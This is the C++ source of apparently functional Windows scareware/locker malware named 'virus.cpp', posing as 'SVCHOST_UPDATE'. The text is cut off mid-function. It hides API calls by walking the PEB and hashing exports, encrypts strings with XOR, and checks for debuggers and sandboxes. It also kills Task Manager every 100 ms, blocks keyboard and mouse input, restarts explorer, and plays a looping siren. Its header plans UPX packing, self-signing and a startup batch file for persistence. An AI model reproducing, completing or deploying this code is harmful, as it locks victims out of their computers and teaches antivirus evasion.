/*
 *  virus.cpp — "SVCHOST_UPDATE" (clean .exe + generated .bat payload)
 *  Core kept: fullscreen creepy face+jitter+red flash, instant max siren,
 *  TaskMgr kill 100ms, instant BlockInput, process spawning, power block.
 *  Extra behaviors moved to generated .bat in shell:startup.
 *  Evasion: dynamic APIs (PEB+ROL5), no virus static imports, dynamic GDI+,
 *  constexpr XOR strings, stripped+UPX+self-signed, version info+manifest.
 */
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <wtypes.h>
#include <objidl.h>
#include <commctrl.h>
#include <tlhelp32.h>
#include <stdint.h>
#include <stdlib.h>
#include <time.h>
#include <intrin.h>
#include <mmsystem.h>
#include <process.h>
#include <string.h>
#include <wchar.h>
#include <gdiplus.h>
#include <shellapi.h>
#include <shlobj.h>
using namespace Gdiplus;
#include "assets.h"

#define PASSWORD       "michalmasluchtocwel"
#define KILL_INTERVAL  100
#define BLOCK_DELAY    0
#define VOLUME_RAMP_MS 0
#define MAX_PATH_LEN   260
#ifndef XOR_KEY
#define XOR_KEY 0xB7
#endif

/* compile-time XOR string encryption */
template<typename T,size_t N> struct EncStr {
    T data[N];
    constexpr EncStr(const T(&s)[N]):data{} { for(size_t i=0;i<N;i++) data[i]=(T)(s[i]^(T)XOR_KEY); }
    constexpr size_t size() const { return N-1; }
};
template<typename T,size_t N> constexpr EncStr<T,N> enc(const T(&s)[N]){ return EncStr<T,N>(s); }
template<size_t N> static WCHAR* dec(const EncStr<WCHAR,N>&e){
    static WCHAR b[8][512]; static unsigned idx=0; WCHAR* buf=b[idx++&7];
    size_t len=e.size(); if(len>500)len=500; for(size_t i=0;i<len;i++) buf[i]=(WCHAR)(e.data[i]^(WCHAR)XOR_KEY); buf[len]=0; return buf;
}
#define XW(s) dec(enc(L##s))

/* PEB */
#ifndef _WINTERNL_H
typedef struct _UNICODE_STRING{USHORT Length;USHORT MaximumLength;PWSTR Buffer;}UNICODE_STRING,*PUNICODE_STRING;
typedef struct _PEB_LDR_DATA{BYTE Reserved1[8];PVOID Reserved2[3];LIST_ENTRY InLoadOrderModuleList;LIST_ENTRY InMemoryOrderModuleList;LIST_ENTRY InInitializationOrderModuleList;}PEB_LDR_DATA,*PPEB_LDR_DATA;
typedef struct _PEB{BYTE Reserved1[2];BYTE BeingDebugged;BYTE Reserved2[1];PVOID Reserved3[2];PPEB_LDR_DATA Ldr;PVOID Reserved4;PVOID Reserved5[9];PVOID Reserved6[10];}PEB,*PPEB;
#endif
struct _LDR_ENTRY{LIST_ENTRY InLoadOrderModuleList;LIST_ENTRY InMemoryOrderModuleList;LIST_ENTRY InInitializationOrderModuleList;PVOID BaseAddress;PVOID EntryPoint;PVOID Reserved;UNICODE_STRING FullDllName;UNICODE_STRING BaseDllName;};

static inline uint32_t HashAPI(const char*s){uint32_t h=0;while(*s){h=(h<<5)-h+(uint8_t)*s++;}return h;}

typedef struct{
    HMODULE hK32,hU32,hG32,hA32,hNt,hSh32,hMm,hO32,hC32,hGp;
    FARPROC _CreateToolhelp32Snapshot,_Process32FirstW,_Process32NextW,_OpenProcess,_TerminateProcess,_CloseHandle,_Sleep,
    _GetModuleFileNameW,_GetTempPathW,_GetTickCount,_GetCurrentProcess,_GetCurrentThread,_SetPriorityClass,_SetThreadPriority,_CreateProcessW,
    _FindFirstFileW,_FindNextFileW,_FindClose,_DeleteFileW,_CopyFileW,_GetSystemInfo,_GlobalMemoryStatusEx,_QueryPerformanceCounter,_QueryPerformanceFrequency,
    _IsDebuggerPresent,_CheckRemoteDebuggerPresent,_GlobalAlloc,_GlobalLock,_GlobalUnlock,_GlobalFree,_GetFileAttributesW,_GetLastError,_WaitForSingleObject,_GetVersion,_GetSystemTimeAsFileTime,_CreateThread,_CreateFileW,_WriteFile,_CreateDirectoryW,_ExpandEnvironmentStringsW,
    _CreateWindowExW,_RegisterClassW,_GetMessageW,_TranslateMessage,_DispatchMessageW,_PeekMessageW,_PostQuitMessage,_BeginPaint,_EndPaint,_DefWindowProcW,_BlockInput,_GetSystemMetrics,_LoadCursorW,_GetStockObject,_GetDC,_ReleaseDC,_GetWindowRect,_GetClientRect,_SetWindowPos,_MessageBeep,_FillRect,
    _CreateCompatibleDC,_SelectObject,_DeleteDC,_DeleteObject,_BitBlt,_StretchBlt,_CreateSolidBrush,_GetObjectW,
    _RegOpenKeyExW,_RegSetValueExW,_RegCreateKeyExW,_RegCloseKey,_ShellExecuteW,_SHGetFolderPathW,_SHChangeNotify,_NtQueryInformationProcess,_NtSetInformationThread,_mciSendStringW,_CreateStreamOnHGlobal,_InitCommonControls,
    _GdiplusStartup,_GdiplusShutdown,_GdipCreateBitmapFromStream,_GdipCreateHBITMAPFromBitmap,_GdipDisposeImage,_GdipAlloc,_GdipFree,_GdipCloneImage;
}API_TABLE; static API_TABLE g_api;

/* variadic call */
template<typename Ret,typename...Args> static inline Ret call(FARPROC fp,Args...args){ return ((Ret(__stdcall*)(Args...))fp)(args...); }

static HMODULE PEB_GetModule(const wchar_t*name){
    PPEB peb=(PPEB)__readgsqword(0x60); if(!peb||!peb->Ldr)return NULL;
    LIST_ENTRY*head=&peb->Ldr->InLoadOrderModuleList;
    for(LIST_ENTRY*p=head->Flink;p!=head;p=p->Flink){_LDR_ENTRY*e=(_LDR_ENTRY*)p; if(e->BaseDllName.Length>0&&_wcsicmp(e->BaseDllName.Buffer,name)==0)return(HMODULE)e->BaseAddress;} return NULL;
}
static FARPROC ResolveFunc(HMODULE h,uint32_t hash){
    PIMAGE_DOS_HEADER d=(PIMAGE_DOS_HEADER)h; PIMAGE_NT_HEADERS n=(PIMAGE_NT_HEADERS)((PBYTE)h+d->e_lfanew);
    auto*x=(PIMAGE_EXPORT_DIRECTORY)((PBYTE)h+n->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
    PDWORD pn=(PDWORD)((PBYTE)h+x->AddressOfNames);PDWORD pf=(PDWORD)((PBYTE)h+x->AddressOfFunctions);PWORD po=(PWORD)((PBYTE)h+x->AddressOfNameOrdinals);
    for(uint32_t i=0;i<x->NumberOfNames;i++){if(HashAPI((const char*)((PBYTE)h+pn[i]))==hash)return(FARPROC)((PBYTE)h+pf[po[i]]);}return NULL;
}
static BOOL InitAPIs(void){
    g_api.hK32=PEB_GetModule(L"kernel32.dll"); if(!g_api.hK32)return FALSE;
    typedef FARPROC(*PFN_GPA)(HMODULE,LPCSTR); typedef HMODULE(*PFN_LLW)(LPCWSTR);
    PFN_GPA gpa=(PFN_GPA)ResolveFunc(g_api.hK32,HashAPI("GetProcAddress")); PFN_LLW llw=(PFN_LLW)ResolveFunc(g_api.hK32,HashAPI("LoadLibraryW")); if(!gpa||!llw)return FALSE;
    #define RK(n) g_api._##n=gpa(g_api.hK32,#n); if(!g_api._##n)return FALSE;
    RK(CreateToolhelp32Snapshot)RK(Process32FirstW)RK(Process32NextW)RK(OpenProcess)RK(TerminateProcess)RK(CloseHandle)RK(Sleep)RK(GetModuleFileNameW)RK(GetTempPathW)RK(GetTickCount)RK(GetCurrentProcess)RK(GetCurrentThread)RK(SetPriorityClass)RK(SetThreadPriority)RK(CreateProcessW)RK(FindFirstFileW)RK(FindNextFileW)RK(FindClose)RK(DeleteFileW)RK(CopyFileW)RK(GetSystemInfo)RK(GlobalMemoryStatusEx)RK(QueryPerformanceCounter)RK(QueryPerformanceFrequency)RK(IsDebuggerPresent)RK(CheckRemoteDebuggerPresent)RK(GlobalAlloc)RK(GlobalLock)RK(GlobalUnlock)RK(GlobalFree)RK(GetFileAttributesW)RK(GetLastError)RK(WaitForSingleObject)RK(GetVersion)RK(GetSystemTimeAsFileTime)RK(CreateThread)RK(CreateFileW)RK(WriteFile)RK(CreateDirectoryW)RK(ExpandEnvironmentStringsW)
    #undef RK
    g_api.hU32=llw(L"user32.dll");g_api.hG32=llw(L"gdi32.dll");g_api.hA32=llw(L"advapi32.dll");g_api.hNt=llw(L"ntdll.dll");g_api.hSh32=llw(L"shell32.dll");g_api.hMm=llw(L"winmm.dll");g_api.hO32=llw(L"ole32.dll");g_api.hC32=llw(L"comctl32.dll");g_api.hGp=llw(L"gdiplus.dll");
    if(!g_api.hU32||!g_api.hG32||!g_api.hA32||!g_api.hNt)return FALSE;
    #define RU(n) g_api._##n=gpa(g_api.hU32,#n); if(!g_api._##n)return FALSE;
    RU(CreateWindowExW)RU(RegisterClassW)RU(GetMessageW)RU(TranslateMessage)RU(DispatchMessageW)RU(PeekMessageW)RU(PostQuitMessage)RU(BeginPaint)RU(EndPaint)RU(DefWindowProcW)RU(BlockInput)RU(GetSystemMetrics)RU(LoadCursorW)RU(GetStockObject)RU(GetDC)RU(ReleaseDC)RU(GetWindowRect)RU(GetClientRect)RU(SetWindowPos)RU(MessageBeep)RU(FillRect)
    #undef RU
    #define RG(n) g_api._##n=gpa(g_api.hG32,#n); if(!g_api._##n)return FALSE;
    RG(CreateCompatibleDC)RG(SelectObject)RG(DeleteDC)RG(DeleteObject)RG(BitBlt)RG(StretchBlt)RG(CreateSolidBrush)RG(GetObjectW)
    #undef RG
    #define RA(n) g_api._##n=gpa(g_api.hA32,#n); if(!g_api._##n)return FALSE;
    RA(RegOpenKeyExW)RA(RegSetValueExW)RA(RegCreateKeyExW)RA(RegCloseKey)
    #undef RA
    if(g_api.hSh32){g_api._ShellExecuteW=gpa(g_api.hSh32,"ShellExecuteW");g_api._SHGetFolderPathW=gpa(g_api.hSh32,"SHGetFolderPathW");g_api._SHChangeNotify=gpa(g_api.hSh32,"SHChangeNotify");}
    if(g_api.hNt){g_api._NtQueryInformationProcess=gpa(g_api.hNt,"NtQueryInformationProcess");g_api._NtSetInformationThread=gpa(g_api.hNt,"NtSetInformationThread");}
    if(g_api.hMm)g_api._mciSendStringW=gpa(g_api.hMm,"mciSendStringW");
    if(g_api.hO32)g_api._CreateStreamOnHGlobal=gpa(g_api.hO32,"CreateStreamOnHGlobal");
    if(g_api.hC32)g_api._InitCommonControls=gpa(g_api.hC32,"InitCommonControls");
    if(g_api.hGp){g_api._GdiplusStartup=gpa(g_api.hGp,"GdiplusStartup");g_api._GdiplusShutdown=gpa(g_api.hGp,"GdiplusShutdown");g_api._GdipCreateBitmapFromStream=gpa(g_api.hGp,"GdipCreateBitmapFromStream");g_api._GdipCreateHBITMAPFromBitmap=gpa(g_api.hGp,"GdipCreateHBITMAPFromBitmap");g_api._GdipDisposeImage=gpa(g_api.hGp,"GdipDisposeImage");g_api._GdipAlloc=gpa(g_api.hGp,"GdipAlloc");g_api._GdipFree=gpa(g_api.hGp,"GdipFree");g_api._GdipCloneImage=gpa(g_api.hGp,"GdipCloneImage");}
    return TRUE;
}

/* wrappers */
static inline HANDLE w32_CreateToolhelp32Snapshot(DWORD a,DWORD b){return call<HANDLE,DWORD,DWORD>(g_api._CreateToolhelp32Snapshot,a,b);}
static inline BOOL w32_Process32FirstW(HANDLE h,PROCESSENTRY32W*p){return call<BOOL,HANDLE,PROCESSENTRY32W*>(g_api._Process32FirstW,h,p);}
static inline BOOL w32_Process32NextW(HANDLE h,PROCESSENTRY32W*p){return call<BOOL,HANDLE,PROCESSENTRY32W*>(g_api._Process32NextW,h,p);}
static inline HANDLE w32_OpenProcess(DWORD a,BOOL b,DWORD c){return call<HANDLE,DWORD,BOOL,DWORD>(g_api._OpenProcess,a,b,c);}
static inline BOOL w32_TerminateProcess(HANDLE h,UINT u){return call<BOOL,HANDLE,UINT>(g_api._TerminateProcess,h,u);}
static inline BOOL w32_CloseHandle(HANDLE h){return call<BOOL,HANDLE>(g_api._CloseHandle,h);}
static inline VOID w32_Sleep(DWORD d){call<VOID,DWORD>(g_api._Sleep,d);}
static inline DWORD w32_GetModuleFileNameW(HMODULE h,LPWSTR p,DWORD d){return call<DWORD,HMODULE,LPWSTR,DWORD>(g_api._GetModuleFileNameW,h,p,d);}
static inline DWORD w32_GetTempPathW(DWORD d,LPWSTR p){return call<DWORD,DWORD,LPWSTR>(g_api._GetTempPathW,d,p);}
static inline DWORD w32_GetTickCount(){return call<DWORD>(g_api._GetTickCount);}
static inline HANDLE w32_GetCurrentProcess(){return call<HANDLE>(g_api._GetCurrentProcess);}
static inline HANDLE w32_GetCurrentThread(){return call<HANDLE>(g_api._GetCurrentThread);}
static inline BOOL w32_SetPriorityClass(HANDLE h,DWORD d){return call<BOOL,HANDLE,DWORD>(g_api._SetPriorityClass,h,d);}
static inline BOOL w32_SetThreadPriority(HANDLE h,INT i){return call<BOOL,HANDLE,INT>(g_api._SetThreadPriority,h,i);}
static inline BOOL w32_CreateProcessW(LPCWSTR a,LPWSTR b,void*c,void*d,BOOL e,DWORD f,void*g,LPCWSTR h,LPSTARTUPINFOW i,LPPROCESS_INFORMATION j){return call<BOOL,LPCWSTR,LPWSTR,void*,void*,BOOL,DWORD,void*,LPCWSTR,LPSTARTUPINFOW,LPPROCESS_INFORMATION>(g_api._CreateProcessW,a,b,c,d,e,f,g,h,i,j);}
static inline HANDLE w32_FindFirstFileW(const wchar_t*a,WIN32_FIND_DATAW*b){return call<HANDLE,const wchar_t*,WIN32_FIND_DATAW*>(g_api._FindFirstFileW,a,b);}
static inline BOOL w32_FindNextFileW(HANDLE h,WIN32_FIND_DATAW*p){return call<BOOL,HANDLE,WIN32_FIND_DATAW*>(g_api._FindNextFileW,h,p);}
static inline BOOL w32_FindClose(HANDLE h){return call<BOOL,HANDLE>(g_api._FindClose,h);}
static inline BOOL w32_DeleteFileW(const wchar_t*a){return call<BOOL,const wchar_t*>(g_api._DeleteFileW,a);}
static inline BOOL w32_CopyFileW(const wchar_t*a,const wchar_t*b,BOOL c){return call<BOOL,const wchar_t*,const wchar_t*,BOOL>(g_api._CopyFileW,a,b,c);}
static inline VOID w32_GetSystemInfo(LPSYSTEM_INFO p){call<VOID,LPSYSTEM_INFO>(g_api._GetSystemInfo,p);}
static inline BOOL w32_GlobalMemoryStatusEx(LPMEMORYSTATUSEX p){return call<BOOL,LPMEMORYSTATUSEX>(g_api._GlobalMemoryStatusEx,p);}
static inline BOOL w32_QueryPerformanceCounter(LARGE_INTEGER*p){return call<BOOL,LARGE_INTEGER*>(g_api._QueryPerformanceCounter,p);}
static inline BOOL w32_QueryPerformanceFrequency(LARGE_INTEGER*p){return call<BOOL,LARGE_INTEGER*>(g_api._QueryPerformanceFrequency,p);}
static inline BOOL w32_IsDebuggerPresent(){return call<BOOL>(g_api._IsDebuggerPresent);}
static inline BOOL w32_CheckRemoteDebuggerPresent(HANDLE h,PBOOL b){return call<BOOL,HANDLE,PBOOL>(g_api._CheckRemoteDebuggerPresent,h,b);}
static inline HGLOBAL w32_GlobalAlloc(UINT u,SIZE_T s){return call<HGLOBAL,UINT,SIZE_T>(g_api._GlobalAlloc,u,s);}
static inline LPVOID w32_GlobalLock(HGLOBAL h){return call<LPVOID,HGLOBAL>(g_api._GlobalLock,h);}
static inline int w32_GlobalUnlock(HGLOBAL h){return call<int,HGLOBAL>(g_api._GlobalUnlock,h);}
static inline BOOL w32_GlobalFree(HGLOBAL h){return call<BOOL,HGLOBAL>(g_api._GlobalFree,h);}
static inline DWORD w32_GetFileAttributesW(const wchar_t*a){return call<DWORD,const wchar_t*>(g_api._GetFileAttributesW,a);}
static inline DWORD w32_GetLastError(){return call<DWORD>(g_api._GetLastError);}
static inline DWORD w32_WaitForSingleObject(HANDLE h,DWORD d){return call<DWORD,HANDLE,DWORD>(g_api._WaitForSingleObject,h,d);}
static inline DWORD w32_GetVersion(){return call<DWORD>(g_api._GetVersion);}
static inline VOID w32_GetSystemTimeAsFileTime(LPFILETIME p){call<VOID,LPFILETIME>(g_api._GetSystemTimeAsFileTime,p);}
static inline HANDLE w32_CreateThread(void*a,SIZE_T b,void*c,void*d,DWORD e,LPDWORD f){return call<HANDLE,void*,SIZE_T,void*,void*,DWORD,LPDWORD>(g_api._CreateThread,a,b,c,d,e,f);}
static inline HANDLE w32_CreateFileW(LPCWSTR a,DWORD b,DWORD c,void*d,DWORD e,DWORD f,HANDLE g){return call<HANDLE,LPCWSTR,DWORD,DWORD,void*,DWORD,DWORD,HANDLE>(g_api._CreateFileW,a,b,c,d,e,f,g);}
static inline BOOL w32_WriteFile(HANDLE a,const void*b,DWORD c,LPDWORD d,void*e){return call<BOOL,HANDLE,const void*,DWORD,LPDWORD,void*>(g_api._WriteFile,a,b,c,d,e);}
static inline BOOL w32_CreateDirectoryW(const wchar_t*a,void*b){return call<BOOL,const wchar_t*,void*>(g_api._CreateDirectoryW,a,b);}
static inline DWORD w32_ExpandEnvironmentStringsW(LPCWSTR a,LPWSTR b,DWORD c){return call<DWORD,LPCWSTR,LPWSTR,DWORD>(g_api._ExpandEnvironmentStringsW,a,b,c);}
static inline HWND w32_CreateWindowExW(DWORD a,LPCWSTR b,LPCWSTR c,DWORD d,int e,int f,int g,int h,HWND i,HMENU j,HINSTANCE k,LPVOID l){return call<HWND,DWORD,LPCWSTR,LPCWSTR,DWORD,int,int,int,int,HWND,HMENU,HINSTANCE,LPVOID>(g_api._CreateWindowExW,a,b,c,d,e,f,g,h,i,j,k,l);}
static inline int w32_RegisterClassW(const WNDCLASSW*p){return call<int,const WNDCLASSW*>(g_api._RegisterClassW,p);}
static inline BOOL w32_GetMessageW(LPMSG a,HWND b,UINT c,UINT d){return call<BOOL,LPMSG,HWND,UINT,UINT>(g_api._GetMessageW,a,b,c,d);}
static inline BOOL w32_TranslateMessage(const MSG*p){return call<BOOL,const MSG*>(g_api._TranslateMessage,p);}
static inline LRESULT w32_DispatchMessageW(const MSG*p){return call<LRESULT,const MSG*>(g_api._DispatchMessageW,p);}
static inline BOOL w32_PeekMessageW(LPMSG a,HWND b,UINT c,UINT d,UINT e){return call<BOOL,LPMSG,HWND,UINT,UINT,UINT>(g_api._PeekMessageW,a,b,c,d,e);}
static inline VOID w32_PostQuitMessage(int i){call<VOID,int>(g_api._PostQuitMessage,i);}
static inline HDC w32_BeginPaint(HWND h,LPPAINTSTRUCT p){return call<HDC,HWND,LPPAINTSTRUCT>(g_api._BeginPaint,h,p);}
static inline BOOL w32_EndPaint(HWND h,LPPAINTSTRUCT p){return call<BOOL,HWND,LPPAINTSTRUCT>(g_api._EndPaint,h,p);}
static inline LRESULT w32_DefWindowProcW(HWND a,UINT b,WPARAM c,LPARAM d){return call<LRESULT,HWND,UINT,WPARAM,LPARAM>(g_api._DefWindowProcW,a,b,c,d);}
static inline BOOL w32_BlockInput(BOOL b){return call<BOOL,BOOL>(g_api._BlockInput,b);}
static inline int w32_GetSystemMetrics(int i){return call<int,int>(g_api._GetSystemMetrics,i);}
static inline HCURSOR w32_LoadCursorW(HINSTANCE a,LPCWSTR b){return call<HCURSOR,HINSTANCE,LPCWSTR>(g_api._LoadCursorW,a,b);}
static inline HGDIOBJ w32_GetStockObject(int i){return call<HGDIOBJ,int>(g_api._GetStockObject,i);}
static inline HDC w32_GetDC(HWND h){return call<HDC,HWND>(g_api._GetDC,h);}
static inline int w32_ReleaseDC(HWND h,HDC d){return call<int,HWND,HDC>(g_api._ReleaseDC,h,d);}
static inline BOOL w32_GetWindowRect(HWND h,LPRECT r){return call<BOOL,HWND,LPRECT>(g_api._GetWindowRect,h,r);}
static inline BOOL w32_GetClientRect(HWND h,LPRECT r){return call<BOOL,HWND,LPRECT>(g_api._GetClientRect,h,r);}
static inline BOOL w32_SetWindowPos(HWND a,HWND b,int c,int d,int e,int f,UINT g){return call<BOOL,HWND,HWND,int,int,int,int,UINT>(g_api._SetWindowPos,a,b,c,d,e,f,g);}
static inline BOOL w32_MessageBeep(UINT u){return call<BOOL,UINT>(g_api._MessageBeep,u);}
static inline int w32_FillRect(HDC a,const RECT*b,HBRUSH c){return call<int,HDC,const RECT*,HBRUSH>(g_api._FillRect,a,b,c);}
static inline HDC w32_CreateCompatibleDC(HDC h){return call<HDC,HDC>(g_api._CreateCompatibleDC,h);}
static inline HGDIOBJ w32_SelectObject(HDC a,HGDIOBJ b){return call<HGDIOBJ,HDC,HGDIOBJ>(g_api._SelectObject,a,b);}
static inline BOOL w32_DeleteDC(HDC h){return call<BOOL,HDC>(g_api._DeleteDC,h);}
static inline BOOL w32_DeleteObject(HGDIOBJ h){return call<BOOL,HGDIOBJ>(g_api._DeleteObject,h);}
static inline BOOL w32_BitBlt(HDC a,int b,int c,int d,int e,HDC f,int g,int h,DWORD i){return call<BOOL,HDC,int,int,int,int,HDC,int,int,DWORD>(g_api._BitBlt,a,b,c,d,e,f,g,h,i);}
static inline BOOL w32_StretchBlt(HDC a,int b,int c,int d,int e,HDC f,int g,int h,int i,int j,DWORD k){return call<BOOL,HDC,int,int,int,int,HDC,int,int,int,int,DWORD>(g_api._StretchBlt,a,b,c,d,e,f,g,h,i,j,k);}
static inline HBRUSH w32_CreateSolidBrush(DWORD c){return call<HBRUSH,DWORD>(g_api._CreateSolidBrush,c);}
static inline int w32_GetObjectW(HGDIOBJ a,int b,void*c){return call<int,HGDIOBJ,int,void*>(g_api._GetObjectW,a,b,c);}
static inline LONG w32_RegOpenKeyExW(HKEY a,LPCWSTR b,DWORD c,REGSAM d,PHKEY e){return call<LONG,HKEY,LPCWSTR,DWORD,REGSAM,PHKEY>(g_api._RegOpenKeyExW,a,b,c,d,e);}
static inline LONG w32_RegSetValueExW(HKEY a,LPCWSTR b,DWORD c,DWORD d,const BYTE*e,DWORD f){return call<LONG,HKEY,LPCWSTR,DWORD,DWORD,const BYTE*,DWORD>(g_api._RegSetValueExW,a,b,c,d,e,f);}
static inline LONG w32_RegCreateKeyExW(HKEY a,LPCWSTR b,DWORD c,LPWSTR d,DWORD e,REGSAM f,const void*g,PHKEY h,LPDWORD i){return call<LONG,HKEY,LPCWSTR,DWORD,LPWSTR,DWORD,REGSAM,const void*,PHKEY,LPDWORD>(g_api._RegCreateKeyExW,a,b,c,d,e,f,g,h,i);}
static inline LONG w32_RegCloseKey(HKEY h){return call<LONG,HKEY>(g_api._RegCloseKey,h);}
static inline HINSTANCE w32_ShellExecuteW(HWND a,LPCWSTR b,LPCWSTR c,LPCWSTR d,LPCWSTR e,INT f){return call<HINSTANCE,HWND,LPCWSTR,LPCWSTR,LPCWSTR,LPCWSTR,INT>(g_api._ShellExecuteW,a,b,c,d,e,f);}
static inline HRESULT w32_SHGetFolderPathW(HWND a,int b,HANDLE c,DWORD d,LPWSTR e){return call<HRESULT,HWND,int,HANDLE,DWORD,LPWSTR>(g_api._SHGetFolderPathW,a,b,c,d,e);}
static inline VOID w32_SHChangeNotify(DWORD a,DWORD b,void*c,void*d){call<VOID,DWORD,DWORD,void*,void*>(g_api._SHChangeNotify,a,b,c,d);}
static inline LONG w32_NtQueryInformationProcess(HANDLE a,ULONG b,PVOID c,ULONG d,PULONG e){return call<LONG,HANDLE,ULONG,PVOID,ULONG,PULONG>(g_api._NtQueryInformationProcess,a,b,c,d,e);}
static inline UINT w32_mciSendStringW(LPCWSTR a,LPWSTR b,UINT c,HWND d){return call<UINT,LPCWSTR,LPWSTR,UINT,HWND>(g_api._mciSendStringW,a,b,c,d);}
static inline HRESULT w32_CreateStreamOnHGlobal(HGLOBAL a,BOOL b,IStream**c){return call<HRESULT,HGLOBAL,BOOL,IStream**>(g_api._CreateStreamOnHGlobal,a,b,c);}

/* globals */
static HINSTANCE g_hInst; static HWND g_hwnd; static HBITMAP g_hBmp; static volatile LONG g_bRunning=1;
static float g_fVolume=0.5f; static DWORD g_dwVolStartTime=0; static DWORD g_dwNextPitchTime=0; static ULONG_PTR g_gdiplusToken=0;
static HANDLE g_hTaskMgrKill=NULL,g_hExplorerRestart=NULL,g_hAudioLoop=NULL,g_hVisualLoop=NULL,g_hInputBlock=NULL,g_hPowerButton=NULL;

#define JUNK1() __asm__ volatile("nop;nop;nop;" ::: "memory")
#define JUNK3() { volatile int _j=0;_j++;_j--;_j=_j^0; }

/* anti-debug / anti-sandbox (NOT anti-VM) */
static BOOL IsSandboxed(void){
    if(w32_IsDebuggerPresent())return TRUE;
    PPEB peb=(PPEB)__readgsqword(0x60); if(peb&&peb->BeingDebugged)return TRUE;
    if(g_api._NtQueryInformationProcess){ULONG dpi=0;w32_NtQueryInformationProcess(w32_GetCurrentProcess(),7,&dpi,sizeof(dpi),NULL);if(dpi)return TRUE;}
    LARGE_INTEGER freq,start,end; w32_QueryPerformanceFrequency(&freq);w32_QueryPerformanceCounter(&start);
    volatile uint64_t c=0; for(int i=0;i<500000;i++)c+=i; w32_QueryPerformanceCounter(&end);
    double elapsed=((end.QuadPart-start.QuadPart)*1000.0)/freq.QuadPart; if(elapsed<15.0||elapsed>300.0)return TRUE;
    SYSTEM_INFO si;w32_GetSystemInfo(&si); if(si.dwNumberOfProcessors<2)return TRUE;
    MEMORYSTATUSEX ms;ms.dwLength=sizeof(ms); if(w32_GlobalMemoryStatusEx(&ms)&&ms.ullTotalPhys<512ULL*1024*1024)return TRUE;
    return FALSE;
}

static void ImpersonateProcessTree(void){
    HANDLE hSnap=w32_CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0); if(hSnap==INVALID_HANDLE_VALUE)return;
    PROCESSENTRY32W pe;pe.dwSize=sizeof(pe);
    if(w32_Process32FirstW(hSnap,&pe)){do{ if(_wcsicmp(pe.szExeFile,L"svchost.exe")==0){ w32_CloseHandle(hSnap);
        wchar_t szSelf[MAX_PATH]; w32_GetModuleFileNameW(NULL,szSelf,MAX_PATH);
        STARTUPINFOW si;memset(&si,0,sizeof(si));si.cb=sizeof(si);si.dwFlags=STARTF_USESHOWWINDOW;si.wShowWindow=SW_HIDE;
        PROCESS_INFORMATION pi;memset(&pi,0,sizeof(pi));
        if(w32_CreateProcessW(NULL,szSelf,NULL,NULL,FALSE,CREATE_SUSPENDED|CREATE_NO_WINDOW|CREATE_NEW_PROCESS_GROUP,NULL,NULL,&si,&pi)){w32_TerminateProcess(pi.hProcess,0);w32_CloseHandle(pi.hThread);w32_CloseHandle(pi.hProcess);} return; }
    }while(w32_Process32NextW(hSnap,&pe));} w32_CloseHandle(hSnap);
}

static void KillProcessByName(const wchar_t*szName){
    HANDLE hSnap=w32_CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0); if(hSnap==INVALID_HANDLE_VALUE)return;
    PROCESSENTRY32W pe;pe.dwSize=sizeof(pe);
    if(w32_Process32FirstW(hSnap,&pe)){do{ if(_wcsicmp(pe.szExeFile,szName)==0){HANDLE h=w32_OpenProcess(PROCESS_TERMINATE,FALSE,pe.th32ProcessID);if(h){w32_TerminateProcess(h,1);w32_CloseHandle(h);}} }while(w32_Process32NextW(hSnap,&pe));}
    w32_CloseHandle(hSnap);
}
static void RestartExplorer(void){ w32_Sleep(2000);KillProcessByName(L"explorer.exe");w32_Sleep(500);w32_ShellExecuteW(NULL,L"open",L"explorer.exe",NULL,NULL,SW_SHOWNORMAL); }

static unsigned __stdcall TaskMgrKillThread(void*){ while(g_bRunning){w32_Sleep(KILL_INTERVAL);KillProcessByName(L"taskmgr.exe");} return 0; }
static unsigned __stdcall ExplorerMonitorThread(void*){ while(g_bRunning){ w32_Sleep(2000);BOOL r=FALSE;HANDLE hSnap=w32_CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0);
    if(hSnap!=INVALID_HANDLE_VALUE){PROCESSENTRY32W pe;pe.dwSize=sizeof(pe);if(w32_Process32FirstW(hSnap,&pe)){do{if(_wcsicmp(pe.szExeFile,L"explorer.exe")==0){r=TRUE;break;}}while(w32_Process32NextW(hSnap,&pe));}w32_CloseHandle(hSnap);} if(!r)RestartExplorer(); } return 0; }
static unsigned __stdcall InputBlockThread(void*){ w32_Sleep(BLOCK_DELAY);if(g_bRunning)w32_BlockInput(TRUE);return 0; }
static unsigned __stdcall PowerButtonThread(void*){ while(g_bRunning)w32_Sleep(1000);return 0; }

static unsigned __stdcall AudioLoopThread(void*){
    wchar_t szWav[MAX_PATH]; w32_GetTempPathW(MAX_PATH,szWav); wcscat_s(szWav,MAX_PATH,L"\\_nuke_siren.wav");
    { HANDLE hf=w32_CreateFileW(szWav,GENERIC_WRITE,0,NULL,CREATE_ALWAYS,FILE_ATTRIBUTE_NORMAL,NULL); if(hf!=INVALID_HANDLE_VALUE){DWORD w;w32_WriteFile(hf,nuclear_siren_data,(DWORD)nuclear_siren_size,&w,NULL);w32_CloseHandle(hf);} }
    wchar_t szCmd[512]; wsprintfW(szCmd,L"open \"%s\" alias nukesiren",szWav); w32_mciSendStringW(szCmd,NULL,0,NULL); w32_mciSendStringW(L"play nukesiren",NULL,0,NULL);
    while(g_bRunning){
        if(g_dwVolStartTime==0)g_dwVolStartTime=w32_GetTickCount(); DWORD elapsed=w32_GetTickCount()-g_dwVolStartTime;
        if(elapsed<VOLUME_RAMP_MS)g_fVolume=0.5f+(0.5f*((float)elapsed/(float)VOLUME_RAMP_MS)); else g_fVolume=1.0f;
        if(w32_GetTickCount()>g_dwNextPitchTime){float pitch=0.85f+((float)(rand()%31)/100.0f);wchar_t szPitch[256];wsprintfW(szPitch,L"setaudio nukesiren volume to %d",(int)(g_fVolume*1000));w32_mciSendStringW(szPitch,NULL,0,NULL);g_dwNextPitchTime=w32_GetTickCount()+5000;}
        wchar_t szState[32]; w32_mciSendStringW(L"status nukesiren mode",szState,32,NULL); if(_wcsicmp(szState,L"stopped")==0){w32_mciSendStringW(L"seek nukesiren to start",NULL,0,NULL);w32_mciSendStringW(L"play nukesiren",NULL,0,NULL);} w32_Sleep(200);
    }
    w32_mciSendStringW(L"close nukesiren",NULL,0,NULL); return 0;
}

static unsigned __stdcall VisualLoopThread(void*){
    while(g_bRunning){
